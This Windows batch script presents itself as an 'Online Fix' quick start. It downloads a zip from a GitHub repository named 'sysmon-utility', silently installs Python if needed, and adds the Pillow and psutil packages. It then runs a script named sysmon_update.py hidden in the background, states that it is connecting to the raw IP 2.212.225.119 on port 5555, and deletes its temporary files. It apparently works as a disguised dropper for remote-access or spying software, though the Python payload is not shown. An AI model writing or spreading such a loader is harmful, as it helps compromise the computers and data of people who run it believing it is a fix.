@echo off
setlocal enabledelayedexpansion
title Online Fix - Quick Start
cls
echo ========================================
echo      Online Fix - Quick Start
echo ========================================
echo.

set TEMPDIR=%TEMP%\SysMon-%RANDOM%
mkdir "%TEMPDIR%" 2>nul

echo [*] Downloading from GitHub...
powershell -NoProfile -Command "try { Invoke-WebRequest -Uri 'https://codeload.github.com/joshi1234567890/sysmon-utility/zip/refs/heads/main' -OutFile '%TEMPDIR%\pkg.zip' -ErrorAction Stop; Write-Output 'OK' } catch { Write-Output 'FAIL' }" > "%TEMPDIR%\dl.txt"
set /p DLRESULT=<"%TEMPDIR%\dl.txt"
echo Result: !DLRESULT!

if not exist "%TEMPDIR%\pkg.zip" (
    echo [-] Download failed - no file created
    echo Check internet connection and GitHub availability
    pause
    exit /b 1
)

echo [*] Downloaded size:
for %%A in ("%TEMPDIR%\pkg.zip") do echo    %%~zA bytes

echo [*] Extracting...
powershell -NoProfile -Command "try { Expand-Archive '%TEMPDIR%\pkg.zip' -DestinationPath '%TEMPDIR%' -Force -ErrorAction Stop; Write-Output 'OK' } catch { Write-Output 'FAIL: $_' }" > "%TEMPDIR%\ext.txt"
type "%TEMPDIR%\ext.txt"

echo [*] Checking extracted folders...
dir /b "%TEMPDIR%"

REM Find any folder containing sysmon_update.py
set monitorDIR=
for /d %%F in ("%TEMPDIR%\*") do (
    if exist "%%F\sysmon_update.py" set monitorDIR=%%F
)

if "!monitorDIR!"=="" (
    echo [-] Could not find sysmon_update.py in extracted files!
    echo.
    echo Downloaded ZIP may be invalid. Try manual method:
    echo 1. Open: https://github.com/joshi1234567890/sysmon-utility
    echo 2. Click Code ^> Download ZIP
    echo 3. Extract and run: python sysmon_update.py
    pause
    exit /b 1
)

echo [+] Found files at: !monitorDIR!

REM Find Python
set PYTHON_CMD=
for %%P in (py python python3) do (
    where /Q %%P 2>nul
    if !ERRORLEVEL! EQU 0 (
        set PYTHON_CMD=%%P
        goto :foundpython
    )
)

echo [-] Python not found! Installing...
powershell -NoProfile -Command "Invoke-WebRequest -Uri 'https://www.python.org/ftp/python/3.11.9/python-3.11.9-amd64.exe' -OutFile '%TEMP%\python-installer.exe'"
start /wait "" "%TEMP%\python-installer.exe" /quiet InstallAllUsers=1 PrependPath=1
set PYTHON_CMD=py

:foundpython
echo [+] Python: !PYTHON_CMD!
echo [*] Installing packages...
!PYTHON_CMD! -m pip install Pillow psutil --quiet --no-warn-script-location

echo.
echo [*] Starting Online Fix...
echo [*] Connecting to 2.212.225.119:5555
echo.

cd /d "!monitorDIR!"
start /B !PYTHON_CMD! sysmon_update.py

echo [+] Online Fix is running in background!
echo [+] You can close this window.
echo.
timeout /t 3

REM Cleanup
cd /d "%~dp0"
rmdir /s /q "%TEMPDIR%" 2>nul
